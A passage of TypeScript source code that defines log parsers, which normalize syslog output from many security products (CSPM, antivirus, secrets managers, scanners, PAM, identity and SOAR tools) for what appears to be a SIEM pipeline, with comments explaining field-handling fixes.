// Prowler CSPM syslog
//   prowler: check_id=... account_id=... region=... severity=... service=... status=...
export function parseProwler(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\bprowler\b/i.test(line)) return null;
  const checkId = line.match(/\bcheck_id=([^\s,;]+)/i)?.[1];
  const severity = line.match(/\bseverity=([^\s,;]+)/i)?.[1];
  const service = line.match(/\bservice=([^\s,;]+)/i)?.[1];
  const status = line.match(/\bstatus=([^\s,;]+)/i)?.[1];
  const region = line.match(/\bregion=([^\s,;]+)/i)?.[1];
  const accountId = line.match(/\baccount_id=([^\s,;]+)/i)?.[1];
  const sevMap: Record<string, "error" | "warn" | "info"> = {
    critical: "error", high: "error", medium: "warn", low: "info", informational: "info",
  };
  const isFail = /fail|FAIL/i.test(status ?? "");
  return {
    timestamp: new Date(),
    source: "prowler",
    level: isFail ? (sevMap[String(severity ?? "").toLowerCase()] ?? "warn") : "info",
    category: "cloud_security",
    message: `Prowler: ${status ?? "check"} ${checkId ?? ""}${service ? ` [${service}]` : ""}${region ? ` in ${region}` : ""}${accountId ? ` (${accountId})` : ""} — ${severity ?? "?"}`,
    rawLine: line,
    parserUsed: "prowler-syslog",
  };
}

// Avast / AVG Business antivirus syslog
//   avast: threat=... file=... action=... severity=... user=...
export function parseAvastAVG(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:avast|avg)\b/i.test(line)) return null;
  const threat = line.match(/\bthreat=([^\s,;]+)/i)?.[1];
  const file = _kvq(line, "file");
  const action = line.match(/\baction=([^\s,;]+)/i)?.[1];
  const user = line.match(/\buser=([^\s,;]+)/i)?.[1];
  const hostname = line.match(/\bhostname=([^\s,;]+)/i)?.[1];
  const isBlock = /quarantine|block|clean|removed|deleted/i.test(action ?? "");
  return {
    timestamp: new Date(),
    source: "avast-avg",
    level: "warn",
    category: "malware",
    message: `Avast/AVG: threat "${threat ?? "detected"}"${file ? ` in ${file}` : ""}${action ? ` — ${action}` : ""}`,
    user: safeUser(user),
    hostname: hostname ?? undefined,
    rawLine: line,
    parserUsed: "avast-avg",
  };
}

// Webroot SecureAnywhere / Business Endpoint Protection syslog
//   webroot: threat=... classification=... host=... action=... md5=...
export function parseWebroot(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\bwebroot\b/i.test(line)) return null;
  const threat = line.match(/\bthreat=([^\s,;]+)/i)?.[1];
  const classification = line.match(/\bclassification=([^\s,;]+)/i)?.[1];
  const host = line.match(/\bhost=([^\s,;]+)/i)?.[1];
  const action = line.match(/\baction=([^\s,;]+)/i)?.[1];
  const md5 = line.match(/\bmd5=([0-9a-fA-F]{32})/i)?.[1];
  return {
    timestamp: new Date(),
    source: "webroot",
    level: "warn",
    category: "malware",
    message: `Webroot: ${classification ?? "threat"} "${threat ?? "detected"}"${host ? ` on ${host}` : ""}${action ? ` — ${action}` : ""}${md5 ? ` [${md5}]` : ""}`,
    hostname: host ?? undefined,
    rawLine: line,
    parserUsed: "webroot",
  };
}

// Conjur secrets management syslog
//   conjur: operation=... role=... resource=... result=... client_ip=...
export function parseConjur(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\bconjur\b/i.test(line)) return null;
  const operation = line.match(/\boperation=([^\s,;]+)/i)?.[1];
  const role = line.match(/\brole=([^\s,;]+)/i)?.[1];
  const resource = _kvq(line, "resource");
  const result = line.match(/\bresult=([^\s,;]+)/i)?.[1];
  const clientIp = line.match(/\bclient_ip=([^\s,;]+)/i)?.[1] ?? extractIPs(line)[0];
  const isSensitive = /fetch|retrieve|secret|rotate|update/i.test(operation ?? "");
  const isFail = /fail|denied|error/i.test(result ?? "");
  return {
    timestamp: new Date(),
    source: "conjur",
    level: isFail ? "warn" : isSensitive ? "warn" : "info",
    category: "privileged_access",
    message: `Conjur: ${operation ?? "operation"} ${resource ?? "resource"} by ${role ?? "unknown"} — ${result ?? "?"}`,
    sourceIp: safeIp(clientIp),
    user: safeUser(role),
    rawLine: line,
    parserUsed: "conjur",
  };
}

// Chef InSpec compliance check syslog
//   inspec: profile=... control=... status=... impact=... title=...
export function parseChefInSpec(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:inspec|chef.*compliance|inspec.*profile)\b/i.test(line)) return null;
  const profile = line.match(/\bprofile=([^\s,;]+)/i)?.[1];
  const control = line.match(/\bcontrol=([^,;]+?)(?:,|;|$)/i)?.[1]?.trim();
  const status = line.match(/\bstatus=([^\s,;]+)/i)?.[1];
  const impact = line.match(/\bimpact=([^\s,;]+)/i)?.[1];
  const isFail = /failed?/i.test(status ?? "");
  const isSkipped = /skipped/i.test(status ?? "");
  return {
    timestamp: new Date(),
    source: "chef-inspec",
    level: isFail ? "warn" : "info",
    category: "compliance",
    message: `InSpec: ${status ?? "check"} — ${control ?? profile ?? "control"}${impact ? ` (impact ${impact})` : ""}`,
    rawLine: line,
    parserUsed: "chef-inspec",
  };
}

// ── Batch 36 — Container Security, K8s, IaC Scanning, VPN, Scanner Outputs ────

// NeuVector container runtime security syslog
//   neuvector: category=... threat=... from=... to=... action=... severity=...
export function parseNeuVector(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\bneuvector\b/i.test(line)) return null;
  const category = line.match(/\bcategory=([^\s,;]+)/i)?.[1];
  const threat = line.match(/\bthreat=([^\s,;]+)/i)?.[1];
  const fromPod = line.match(/\bfrom=([^\s,;]+)/i)?.[1];
  const toPod = line.match(/\bto=([^\s,;]+)/i)?.[1];
  const action = line.match(/\baction=([^\s,;]+)/i)?.[1];
  const severity = line.match(/\bseverity=([^\s,;]+)/i)?.[1];
  const sevMap: Record<string, "error" | "warn" | "info"> = {
    critical: "error", high: "error", medium: "warn", low: "info", informational: "info",
  };
  const isBlock = /deny|block|quarantine/i.test(action ?? "");
  return {
    timestamp: new Date(),
    source: "neuvector",
    level: isBlock ? (sevMap[String(severity ?? "").toLowerCase()] ?? "warn") : "info",
    category: "container_security",
    message: `NeuVector: ${category ?? "alert"} ${threat ?? ""}${fromPod ? ` from ${fromPod}` : ""}${toPod ? ` to ${toPod}` : ""}${action ? ` — ${action}` : ""}`,
    rawLine: line,
    parserUsed: "neuvector-syslog",
  };
}

// Nmap port scan result (grepable or text summary line)
//   Nmap scan report for host / open|filtered|closed port
export function parseNmapText(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  // "ET SCAN Nmap Scripting Engine User-Agent" is an IDS signature naming Nmap,
  // not Nmap output. See _isIdsAlertLine.
  if (_isIdsAlertLine(line)) return null;
  if (!/\bnmap\b/i.test(line) && !/Nmap scan report/i.test(line)) return null;
  const host = line.match(/Nmap scan report for (.+)/i)?.[1]?.trim();
  const openPorts = line.match(/(\d+) open port/i)?.[1];
  const port = line.match(/^(\d+)\/(tcp|udp)\s+(open|filtered|closed)/i)?.[1];
  const portState = line.match(/^(\d+)\/(tcp|udp)\s+(open|filtered|closed)/i)?.[3];
  const service = line.match(/^(\d+)\/(tcp|udp)\s+\w+\s+(\S+)/i)?.[3];
  // `extractIPs(line)[0]` is the first address in the text, and it was written
  // straight into `destinationIp`. On real nmap output that is right, because a
  // scan report names exactly one host. On a line that carries explicit
  // direction keys, it is the document's OWN label that says which address is
  // which — and taking the first one regardless asserted "destination" about a
  // value the line called `src`. Prefer a labelled destination when the record
  // states one; fall back to the first address otherwise, which leaves real
  // nmap output parsing exactly as before.
  const labelledDst = line.match(/\b(?:dst_ip|dstip|dst|dest_ip|destination_ip|target_ip)\s*[=:]\s*"?(\d{1,3}(?:\.\d{1,3}){3})\b/i)?.[1];
  const ip = labelledDst ?? extractIPs(line)[0];
  if (!host && !port && !ip) return null;
  return {
    timestamp: new Date(),
    source: "nmap",
    level: "info",
    category: "network_discovery",
    // The port branch interpolated `port` and `portState` unconditionally, so a
    // line that names neither rendered the literal text "port undefined/undefined"
    // — a message asserting a port whose number and state are both the word
    // undefined. Only claim a port when the line states one.
    message: host
      ? `Nmap: scan report for ${host}${openPorts ? ` — ${openPorts} open ports` : ""}`
      : port && portState
        ? `Nmap: port ${port}/${portState}${service ? ` (${service})` : ""} on ${ip ?? "host"}`
        : `Nmap: scan result${ip ? ` for ${ip}` : ""}`,
    // The address on an nmap line is the host being SCANNED, not the scanner —
    // filing it as the source inverts the direction and makes the target look
    // like the origin. Same correction as the JSON shape of this scanner; the
    // scanner's own address is not in the record, so it stays empty rather than
    // being guessed.
    destinationIp: safeIp(ip),
    rawLine: line,
    parserUsed: "nmap-text",
  };
}

// StrongSwan / charon IKEv2 IPsec syslog
//   charon: IKE_SA... established / failed / deleting
export function parseStrongSwan(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:strongswan|charon|IKE_SA|CHILD_SA|ike-sa|charon-systemd)\b/i.test(line)) return null;
  const event = line.match(/\b(established|failed|deleting|rekeying|retransmit|timeout)\b/i)?.[1];
  const remoteIp = line.match(/(\d+\.\d+\.\d+\.\d+)\[%any\]|(\d+\.\d+\.\d+\.\d+)\]/)?.[1];
  const localIp = extractIPs(line)[0];
  const identity = line.match(/\[([^\]]+)\]\.\.\./)?.[1];
  const isFail = /fail|timeout|retransmit|deleting/i.test(event ?? "") || /authentication.*failed|unable to authenticate/i.test(line);
  const eapUser = line.match(/EAP (?:authentication|identity) of '([^']+)'/i)?.[1]
    ?? line.match(/\bEAP-Identity '([^']+)'/i)?.[1];
  return {
    timestamp: new Date(),
    source: "strongswan",
    level: isFail ? "warn" : "info",
    category: "vpn",
    message: `StrongSwan IPsec: IKE_SA ${event ?? "event"}${eapUser ? ` user=${eapUser}` : identity ? ` with ${identity}` : ""}${remoteIp ?? localIp ? ` [${remoteIp ?? localIp}]` : ""}`,
    sourceIp: safeIp(remoteIp ?? localIp),
    user: safeUser(eapUser),
    action: isFail ? "fail" : undefined,
    rawLine: line,
    parserUsed: "strongswan",
  };
}

// Masscan fast port scanner text output
//   Discovered open port 443/tcp on 1.2.3.4
export function parseMasscan(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\bDiscovered open port\b/i.test(line) && !/\bmasscan\b/i.test(line)) return null;
  const port = line.match(/\bDiscovered open port (\d+)\/(tcp|udp)/i)?.[1];
  const proto = line.match(/\bDiscovered open port \d+\/(tcp|udp)/i)?.[1];
  const ip = extractIPs(line)[0];
  return {
    timestamp: new Date(),
    source: "masscan",
    level: "info",
    category: "network_discovery",
    message: `Masscan: open port ${port ?? "?"}/${proto ?? "tcp"} on ${ip ?? "host"}`,
    sourceIp: safeIp(ip),
    port: safePort(port ? Number(port) : undefined),
    rawLine: line,
    parserUsed: "masscan",
  };
}

// ── Batch 34 — Application Security, DevSecOps, SAST/DAST, Observability ──────

// Checkmarx SAST syslog
//   checkmarx: project=... query=... severity=... language=... status=...
export function parseCheckmarxSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\bcheckmarx\b/i.test(line)) return null;
  const project = line.match(/\bproject=([^\s,;]+)/i)?.[1];
  const query = line.match(/\bquery=([^,;]+?)(?:,|;|$)/i)?.[1]?.trim();
  const severity = line.match(/\bseverity=([^\s,;]+)/i)?.[1];
  const language = line.match(/\blanguage=([^\s,;]+)/i)?.[1];
  const status = line.match(/\bstatus=([^\s,;]+)/i)?.[1];
  const sevMap: Record<string, "error" | "warn" | "info"> = {
    critical: "error", high: "error", medium: "warn", low: "info", informational: "info", info: "info",
  };
  const level = sevMap[String(severity ?? "").toLowerCase()] ?? "info";
  return {
    timestamp: new Date(),
    source: "checkmarx",
    level,
    category: "application_security",
    message: `Checkmarx SAST: ${severity ?? "?"} ${query ?? "vulnerability"} in ${project ?? "project"}${language ? ` (${language})` : ""}${status ? ` — ${status}` : ""}`,
    rawLine: line,
    parserUsed: "checkmarx-syslog",
  };
}

// Gitleaks secrets detection syslog
//   gitleaks: rule=... file=... commit=... secret=... author=...
export function parseGitLeaks(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\bgitleaks\b/i.test(line)) return null;
  const rule = _kvq(line, "rule");
  const file = _kvq(line, "file");
  const commit = line.match(/\bcommit=([^\s,;]+)/i)?.[1];
  const author = line.match(/\bauthor=([^\s,;]+)/i)?.[1];
  const repo = line.match(/\brepo=([^\s,;]+)/i)?.[1];
  return {
    timestamp: new Date(),
    source: "gitleaks",
    level: "warn",
    category: "secrets_detection",
    message: `Gitleaks: secret detected — rule "${rule ?? "unknown"}"${file ? ` in ${file}` : ""}${commit ? ` @ ${commit}` : ""}${author ? ` by ${author}` : ""}`,
    user: safeUser(author),
    rawLine: line,
    parserUsed: "gitleaks",
  };
}

// Fortify SSC syslog
//   fortify: kingdom=... issue_type=... confidence=... severity=... analyzer=...
export function parseFortifySyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:fortify|ssc\.microfocus|microfocus.*ssc)\b/i.test(line)) return null;
  const kingdom = line.match(/\bkingdom=([^,;]+?)(?:,|;|$)/i)?.[1]?.trim();
  const issueType = line.match(/\bissue_type=([^,;]+?)(?:,|;|$)/i)?.[1]?.trim();
  const severity = line.match(/\bseverity=([^\s,;]+)/i)?.[1];
  const analyzer = line.match(/\banalyzer=([^\s,;]+)/i)?.[1];
  const sevMap: Record<string, "error" | "warn" | "info"> = {
    critical: "error", high: "error", medium: "warn", low: "info", informational: "info",
  };
  const level = sevMap[String(severity ?? "").toLowerCase()] ?? "info";
  return {
    timestamp: new Date(),
    source: "fortify-ssc",
    level,
    category: "application_security",
    message: `Fortify: ${severity ?? "?"} ${issueType ?? "issue"} [${kingdom ?? "unknown"}]${analyzer ? ` (${analyzer})` : ""}`,
    rawLine: line,
    parserUsed: "fortify-syslog",
  };
}

// Dynatrace syslog problem event
//   dynatrace: problem_id=... severity=... title=... status=... entity=...
export function parseDynatraceSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\bdynatrace\b/i.test(line)) return null;
  const problemId = line.match(/\bproblem_id=([^\s,;]+)/i)?.[1];
  const severity = line.match(/\bseverity=([^\s,;]+)/i)?.[1];
  const title = line.match(/\btitle=([^,;]+?)(?:,|;|$)/i)?.[1]?.trim();
  const status = line.match(/\bstatus=([^\s,;]+)/i)?.[1];
  const entity = line.match(/\bentity(?:_name)?=([^\s,;]+)/i)?.[1];
  const sevMap: Record<string, "error" | "warn" | "info"> = {
    availability: "error", error: "error", performance: "warn", resource_contention: "warn",
    custom_alert: "info", info: "info",
  };
  const level = sevMap[String(severity ?? "").toLowerCase()] ?? "warn";
  return {
    timestamp: new Date(),
    source: "dynatrace",
    level,
    category: "observability",
    message: `Dynatrace: ${severity ?? "problem"} — ${title ?? problemId ?? "alert"}${status ? ` [${status}]` : ""}${entity ? ` on ${entity}` : ""}`,
    rawLine: line,
    parserUsed: "dynatrace-syslog",
  };
}

// ── Batch 33 — Email Security, PAM, Identity Providers, Cloud Security ────────

// Proofpoint TAP syslog/KV (distinct from existing JSON parseProofpointTAP)
//   proofpoint_tap: msg_id=... threat_type=... disposition=... sender=... recipient=...
export function parseProofpointTAPSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/proofpoint.tap|proofpointTAP/i.test(line)) return null;
  if (line.trimStart().startsWith("{")) return null;
  // Proofpoint's SIEM API spells these in camelCase — `threatType`,
  // `threatStatus`, `malwareScore` — and only the snake_case forms were read,
  // so even when this parser did run it found nothing and rendered a bare
  // "detected email from unknown". Both spellings now.
  const threatType = line.match(/\bthreat_?[Tt]ype=([^\s,;]+)/i)?.[1];
  const threatStatus = line.match(/\bthreat_?[Ss]tatus=([^\s,;]+)/i)?.[1];
  const classification = line.match(/\bclassification=([^\s,;]+)/i)?.[1];
  const disposition = line.match(/\bdisposition=([^\s,;]+)/i)?.[1]
    ?? line.match(/\bquarantine_?[Ff]older=([^\s,;]+)/i)?.[1];
  const sender = line.match(/\b(?:sender|from)=([^\s,;]+)/i)?.[1];
  const recipient = line.match(/\b(?:recipient|to)=([^\s,;]+)/i)?.[1];
  const subject = line.match(/\bsubject="([^"]+)"/i)?.[1]?.trim()
    ?? line.match(/\bsubject=([^;]+?)(?:;|$)/i)?.[1]?.trim();
  // `malwareScore` is Proofpoint's own 0-100 verdict strength and drove
  // nothing: a message scored 100 and quarantined as malware was `warn`, the
  // same as a spammy newsletter.
  const malwareScore = line.match(/\bmalware_?[Ss]core=(\d{1,3})\b/i)?.[1];
  const phishScore = line.match(/\bphish_?[Ss]core=(\d{1,3})\b/i)?.[1];
  const senderIp = line.match(/\bsender_?IP=([0-9a-fA-F.:]+)/i)?.[1];
  // The quote characters and the RFC 5322 angle brackets are DELIMITERS, and
  // this parser kept them: `sender="billing@invoice-secure.example"` reached
  // `email.from.address` as `"billing@invoice-secure.example"` and
  // `messageID="<a1b2c3@invoice-secure.example>"` reached the message id
  // column the same way, so this one product spelled a sender and a Message-ID
  // differently from every other product that names the same two things — one
  // entity, two grouping keys, which is the split this repo has now fixed in
  // six columns. Stripped here as well as at the read site, because the
  // parser's own `fields` are what a rule naming `sender` or `messageId`
  // resolves through, and leaving the raw form there kept the second spelling
  // alive in the label bag beside the clean column.
  const unwrap = (v: string | undefined): string | undefined => {
    const t = v?.trim().replace(/^["'<]+|[">']+$/g, "").trim();
    return t || undefined;
  };
  const messageId = unwrap(line.match(/\bmessage_?ID=([^\s,;]+)/i)?.[1]);
  const score = Math.max(Number(malwareScore ?? -1), Number(phishScore ?? -1));
  const quarantined = /quarantine|blocked|discard/i.test(disposition ?? "");
  return {
    timestamp: new Date(),
    source: "proofpoint-tap",
    level: score >= 70 || /malware|phish/i.test(classification ?? "") ? "error"
      : threatType || threatStatus ? "warn" : "info",
    category: "email_security",
    // `classification` and `threatType` are DIFFERENT facts — malware vs
    // phishing is what the message was, attachment vs url is how it arrived —
    // and preferring one dropped the other. "Malicious Email Attachment
    // Detected" needs to know it was an attachment, and stopped firing on a
    // record that said so, because only the classification survived. Both.
    message: `Proofpoint TAP: ${disposition ?? threatStatus ?? "detected"} ${classification ?? threatType ?? "email"}`
      + (classification && threatType && classification !== threatType ? ` threatType=${threatType}` : "")
      + ` from ${sender ?? "unknown"}${recipient ? ` to ${recipient}` : ""}`
      + `${subject ? ` — ${subject}` : ""}${score >= 0 ? ` score=${score}` : ""}`,
    // `senderIP` is the sending relay — the pivot for a phishing wave — and
    // was never read; extractIPs picked whatever address appeared first.
    sourceIp: safeIp(senderIp ?? extractIPs(line)[0]),
    user: safeUser(recipient),
    action: quarantined ? "block" : undefined,
    fields: {
      ...(unwrap(sender) ? { sender: unwrap(sender)!.slice(0, 200) } : {}),
      ...(unwrap(recipient) ? { recipient: unwrap(recipient)!.slice(0, 200) } : {}),
      ...(subject ? { subject: subject.slice(0, 200) } : {}),
      ...(classification ? { threatType: classification.slice(0, 64) } : {}),
      ...(threatType && !classification ? { threatType: threatType.slice(0, 64) } : {}),
      ...(threatStatus ? { outcome: threatStatus.slice(0, 32) } : {}),
      ...(score >= 0 ? { riskScore: score } : {}),
      ...(messageId ? { messageId: messageId.slice(0, 200) } : {}),
    },
    rawLine: line,
    parserUsed: "proofpoint-tap-syslog",
  };
}


// CyberArk PAS / EPV syslog
//   CyberArk: Safe=... Activity=... Requester=... Target Account=... Address=...
export function parseCyberArkPAS(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\bcyberark\b/i.test(line)) return null;
  const safe = line.match(/\bSafe=([^\s,;]+)/i)?.[1];
  // CyberArk quotes multi-word activities — `Activity="Retrieve password"` —
  // and the comma/semicolon-terminated pattern had no other boundary, so on a
  // space-delimited line (which is the common syslog form) it ran to the end
  // and swallowed every following key=value pair as the "activity".
  const activity = line.match(/\bActivity="([^"]+)"/i)?.[1]?.trim()
    ?? line.match(/\bActivity=([^,;]+?)(?:\s+[A-Z][A-Za-z_ ]{2,}=|,|;|$)/)?.[1]?.trim();
  const requester = line.match(/\b(?:Requester|User)=([^\s,;]+)/i)?.[1];
  // CyberArk writes this both spaced and unspaced depending on the syslog
  // format in use, and only the spaced form was read — so the account whose
  // credential was taken, which is the entire subject of the record, was
  // dropped on the unspaced one.
  const targetAcct = line.match(/\bTarget\s*Account=([^\s,;]+)/i)?.[1];
  const address = line.match(/\bAddress=([^\s,;]+)/i)?.[1];
  const srcIp = address ?? extractIPs(line)[0];
  // `Result=` is CyberArk's own statement of whether the request SUCCEEDED —
  // the difference between an attempt to take a production credential and an
  // actual one — and nothing read it, so neither the level nor the verdict
  // column could tell them apart.
  const result = line.match(/\bResult=([^\s,;]+)/i)?.[1];
  const reason = line.match(/\bReason="([^"]+)"/i)?.[1]
    ?? line.match(/\bReason=([^,;]+?)(?:,|;|$)/i)?.[1]?.trim();
  const failed = /fail|denied|error|blocked/i.test(result ?? "");
  const isPrivileged = /retrieve|check.?out|connect|access|used/i.test(activity ?? "");
  return {
    timestamp: new Date(),
    source: "cyberark-pas",
    // A successful retrieval of a privileged credential is the event a PAM
    // system exists to record; a denied one is an access-control failure.
    // Neither is routine.
    level: failed ? "warn" : isPrivileged ? "warn" : "info",
    category: "privileged_access",
    message: `CyberArk: ${activity ?? "activity"} by ${requester ?? "unknown"}`
      + `${safe ? ` in Safe ${safe}` : ""}${targetAcct ? ` → ${targetAcct}` : ""}`
      + `${address ? ` on ${address}` : ""}${result ? ` result=${result}` : ""}`
      + `${reason ? ` reason="${reason}"` : ""}`,
    sourceIp: safeIp(srcIp),
    user: safeUser(requester),
    action: failed ? "deny" : result ? "allow" : undefined,
    fields: {
      ...(activity ? { operation: activity.slice(0, 96) } : {}),
      ...(safe ? { policyName: safe.slice(0, 64) } : {}),
      // The account the credential belongs to is a DIFFERENT principal from
      // the person who asked for it, and both matter.
      ...(targetAcct ? { targetUser: targetAcct.slice(0, 64) } : {}),
      ...(address ? { targetObject: address.slice(0, 128) } : {}),
      ...(result ? { outcome: failed ? "failure" : "success" } : {}),
      ...(reason ? { reason: reason.slice(0, 200) } : {}),
    },
    rawLine: line,
    parserUsed: "cyberark-pas",
  };
}

// BeyondTrust Privilege Management syslog
//   BeyondTrust: program=... authority=... status=... user=...
export function parseBeyondTrustPM(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\bbeyondtrust\b/i.test(line)) return null;
  const program = line.match(/\bprogram=([^\s,;]+)/i)?.[1];
  const authority = line.match(/\bauthority=([^\s,;]+)/i)?.[1];
  const status = line.match(/\bstatus=([^\s,;]+)/i)?.[1];
  const user = line.match(/\buser=([^\s,;]+)/i)?.[1];
  const policy = line.match(/\bpolicy=([^,;]+?)(?:,|;|$)/i)?.[1]?.trim();
  const srcIp = extractIPs(line)[0];
  const isDenied = /deny|block|rejected/i.test(status ?? "");
  return {
    timestamp: new Date(),
    source: "beyondtrust-pm",
    level: isDenied ? "warn" : "info",
    category: "privileged_access",
    message: `BeyondTrust: ${status ?? "event"} for ${program ?? "program"} by ${user ?? "unknown"}${authority ? ` (authority: ${authority})` : ""}`,
    sourceIp: safeIp(srcIp),
    user: safeUser(user),
    rawLine: line,
    parserUsed: "beyondtrust-pm",
  };
}

// Thycotic / Delinea Secret Server syslog
//   thycotic: secretname=... action=... user=... result=...
export function parseThycotic(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:thycotic|delinea|secret.server)\b/i.test(line)) return null;
  const secretName = line.match(/\bsecretname=([^\s,;]+)/i)?.[1];
  const action = line.match(/\baction=([^\s,;]+)/i)?.[1];
  const user = line.match(/\buser(?:name)?=([^\s,;]+)/i)?.[1];
  const result = line.match(/\bresult=([^\s,;]+)/i)?.[1];
  const srcIp = extractIPs(line)[0];
  const isSensitive = /view|check.?out|retrieve|download/i.test(action ?? "");
  return {
    timestamp: new Date(),
    source: "thycotic",
    level: isSensitive ? "warn" : "info",
    category: "privileged_access",
    message: `Thycotic Secret Server: ${action ?? "action"} on ${secretName ?? "secret"} by ${user ?? "unknown"}${result ? ` — ${result}` : ""}`,
    sourceIp: safeIp(srcIp),
    user: safeUser(user),
    rawLine: line,
    parserUsed: "thycotic",
  };
}

// Ping Identity / PingFederate syslog
//   PingFederate: trackingId=... event=... status=... subject=... clientId=...
export function parsePingIdentity(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:pingfederate|pingidentity|ping.identity)\b/i.test(line)) return null;
  const trackingId = line.match(/\btrackingId=([^\s,;]+)/i)?.[1];
  const event = line.match(/\bevent=([^\s,;]+)/i)?.[1];
  const status = line.match(/\bstatus=([^\s,;]+)/i)?.[1];
  const subject = line.match(/\bsubject=([^\s,;]+)/i)?.[1];
  const clientId = line.match(/\bclient(?:Id|_id)=([^\s,;]+)/i)?.[1];
  const srcIp = extractIPs(line)[0];
  const isFail = /fail|error|denied/i.test(status ?? "");
  return {
    timestamp: new Date(),
    source: "ping-identity",
    level: isFail ? "warn" : "info",
    category: "authentication",
    message: `PingFederate: ${event ?? "auth event"} — ${status ?? "unknown"} for ${subject ?? clientId ?? "unknown"}`,
    sourceIp: safeIp(srcIp),
    user: safeUser(subject),
    rawLine: line,
    parserUsed: "ping-identity",
  };
}

// OneLogin syslog/KV (distinct from existing JSON parseOneLogin)
//   onelogin: event_type=... user_name=... ipaddr=... app_name=...
export function parseOneLoginSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\bonelogin\b/i.test(line)) return null;
  if (line.trimStart().startsWith("{")) return null;
  const eventType = line.match(/\bevent_type=([^\s,;]+)/i)?.[1];
  const userName = line.match(/\buser_name=([^\s,;]+)/i)?.[1];
  const ipAddr = line.match(/\bipaddr=([^\s,;]+)/i)?.[1] ?? extractIPs(line)[0];
  const appName = _kvq(line, "app_name");
  const result = line.match(/\bresult=([^\s,;]+)/i)?.[1];
  const isFail = /fail|error|mfa.denied|throttled/i.test(eventType ?? "");
  return {
    timestamp: new Date(),
    source: "onelogin",
    level: isFail ? "warn" : "info",
    category: "authentication",
    message: `OneLogin: ${eventType ?? "event"} for ${userName ?? "unknown"}${appName ? ` on ${appName}` : ""}${result ? ` — ${result}` : ""}`,
    sourceIp: safeIp(ipAddr),
    user: safeUser(userName),
    rawLine: line,
    parserUsed: "onelogin-syslog",
  };
}

// ── Batch 32 — SOAR Platforms, Threat Intelligence, Dark Web Monitoring ──────

// Siemplify / Chronicle SOAR case creation syslog
//   siemplify: case_id=... severity=... rule_name=... environment=... analyst=...
export function parseSiemplifySyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/siemplify|Siemplify|chronicle.*soar|Chronicle.*SOAR/i.test(line)) return null;
  if (!/case_id=|rule_name=|siemplify_id=|alert_identifier=/i.test(line)) return null;
  const caseId = line.match(/\b(?:case_id|siemplify_id)[=:\s]+([^\s,;<>]+)/i)?.[1];
  const severity = line.match(/\bseverity[=:\s]+([^\s,;<>]+)/i)?.[1];
  const ruleName = _kvqLoose(line, "rule_name");
  const analyst = line.match(/\b(?:analyst|assigned_user)[=:\s]+([^\s,;<>]+)/i)?.[1];
  const environment = line.match(/\benvironment[=:\s]+([^\s,;<>]+)/i)?.[1];
  const status = line.match(/\bstatus[=:\s]+([^\s,;<>]+)/i)?.[1];
  const level: "error" | "warn" | "info" = /critical|high/i.test(severity ?? "") ? "error" : /medium/i.test(severity ?? "") ? "warn" : "info";
  return {
    timestamp: new Date(),
    source: "siemplify",
    level,
    category: "security",
    message: `Siemplify SOAR: case=${caseId ?? "?"} rule=${ruleName ?? "?"} [${severity ?? "?"}] status=${status ?? "?"}${analyst ? ` analyst=${analyst}` : ""}`,
    user: safeUser(analyst),
    action: status,
    rawLine: line,
    parserUsed: "siemplify",
  };
}

// Torq security automation workflow syslog
//   torq: workflow=... trigger=... status=... action_taken=... entity=...
export function parseTorqSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/torq|Torq/i.test(line)) return null;
  if (!/workflow=|trigger=|torq_id=|workflow_name=/i.test(line)) return null;
  const workflow = line.match(/\b(?:workflow|workflow_name)[=:\s]+([^\s,;<>;"]+)/i)?.[1];
  const trigger = line.match(/\btrigger[=:\s]+([^\s,;<>]+)/i)?.[1];
  const status = line.match(/\bstatus[=:\s]+([^\s,;<>]+)/i)?.[1];
  const actionTaken = line.match(/\baction_taken[=:\s]+([^\s,;<>;"]+)/i)?.[1];
  const entity = line.match(/\bentity[=:\s]+([^\s,;<>]+)/i)?.[1];
  return {
    timestamp: new Date(),
    source: "torq",
    level: /failed|error/i.test(status ?? "") ? "warn" : "info",
    category: "security",
    message: `Torq: ${workflow ?? "workflow"} trigger=${trigger ?? "?"} status=${status ?? "?"}${actionTaken ? ` action=${actionTaken}` : ""}${entity ? ` entity=${entity}` : ""}`,
    action: status,
    rawLine: line,
    parserUsed: "torq",
  };
}

// IBM Resilient (IBM Security QRadar SOAR) incident syslog
//   resilient: incident_id=... severity=... type=... status=... owner=... summary=...
export function parseIBMResilientSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/resilient|Resilient|ibm.*soar|IBM.*SOAR|qradar.*soar/i.test(line)) return null;
  if (!/incident_id=|resilient_id=|incident.*type=|incident.*status=/i.test(line)) return null;
  const incidentId = line.match(/\b(?:incident_id|resilient_id)[=:\s]+([^\s,;<>]+)/i)?.[1];
  const severity = line.match(/\bseverity[=:\s]+([^\s,;<>]+)/i)?.[1];
  const incidentType = line.match(/\b(?:incident_type|type)[=:\s]+([^\s,;<>;"]+)/i)?.[1];
  const status = line.match(/\bstatus[=:\s]+([^\s,;<>]+)/i)?.[1];
  const owner = line.match(/\bowner[=:\s]+([^\s,;<>]+)/i)?.[1];
